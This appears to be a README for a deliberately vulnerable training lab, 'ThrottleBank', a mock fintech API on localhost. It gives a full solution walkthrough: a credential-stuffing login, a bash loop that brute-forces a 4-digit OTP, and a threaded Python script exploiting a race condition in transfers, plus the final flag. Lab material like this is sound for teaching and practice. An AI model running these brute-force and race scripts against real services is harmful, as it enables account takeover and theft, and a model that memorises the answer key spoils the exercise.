# ThrottleBank — Boss App

**Category:** 02-rate-limiting
**Stack:** Node.js / Express
**Port:** 10000

---

## Scenario

ThrottleBank is a fintech startup. Their API has three rate-limiting vulnerabilities that individually look minor — together, they let an attacker drain a customer's account without ever knowing the victim's credentials.

## Quick Start

```bash
chmod +x run.sh
./run.sh   # port 10000
```

Visit: `http://localhost:10000`

Point Burp Suite at your browser before you start.

---

## Attack Chain

### Stage 1 — Credential Stuffing (`/api/login`)

No rate limit on the login endpoint. Brute-force your way in.

**Known accounts:** `jdoe / letmein123` | `victim / sunshine99`

```bash
curl -c cookies.txt -X POST http://localhost:10000/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"jdoe","password":"letmein123"}'
```

Successful login triggers an OTP (printed to server console).

---

### Stage 2 — OTP Brute Force (`/api/verify-otp`)

No rate limit on OTP verification. Brute-force the 4-digit code.

```bash
for code in $(seq -w 0 9999); do
  r=$(curl -s -b cookies.txt -X POST http://localhost:10000/api/verify-otp \
    -H "Content-Type: application/json" -d "{\"otp\":\"$code\"}")
  echo "$r" | grep -q transfer_token && echo "OTP: $code" && echo "$r" && break
done
```

A successful verify returns a `transfer_token`.

---

### Stage 3 — TOCTOU Race (`/api/transfer`)

The balance check and deduction are non-atomic — 100ms async gap between them. Fire 15 parallel transfers. They all pass the balance check before any deduction runs.

```bash
python3 -c "
import urllib.request, json, threading

def transfer():
    req = urllib.request.Request(
        'http://localhost:10000/api/transfer',
        data=json.dumps({'transfer_token': '<your_token>', 'amount': 490}).encode(),
        headers={'Content-Type': 'application/json', 'Cookie': 'tb_sess=<your_session>'})
    with urllib.request.urlopen(req, timeout=5) as r:
        d = json.loads(r.read())
        if d.get('flag'): print('FLAG:', d['flag'])

threads = [threading.Thread(target=transfer) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()
"
```

**Final Flag:** `TB{throttlebank_fully_drained_all_3_stages}` — appears when `attacker_balance >= 500`.

---

## Progress Check

```bash
curl http://localhost:10000/api/status
```

Shows current balances and which stages you've completed.

---

## Chain Summary

```
[Stage 1]  No login rate limit → credential stuffing → valid session
    ↓
[Stage 2]  No OTP rate limit → brute 4-digit code → transfer token
    ↓
[Stage 3]  TOCTOU race on transfer → spend more than the balance
    ↓
[Owned]    attacker_balance ≥ 500 → TB{throttlebank_fully_drained_all_3_stages}
```
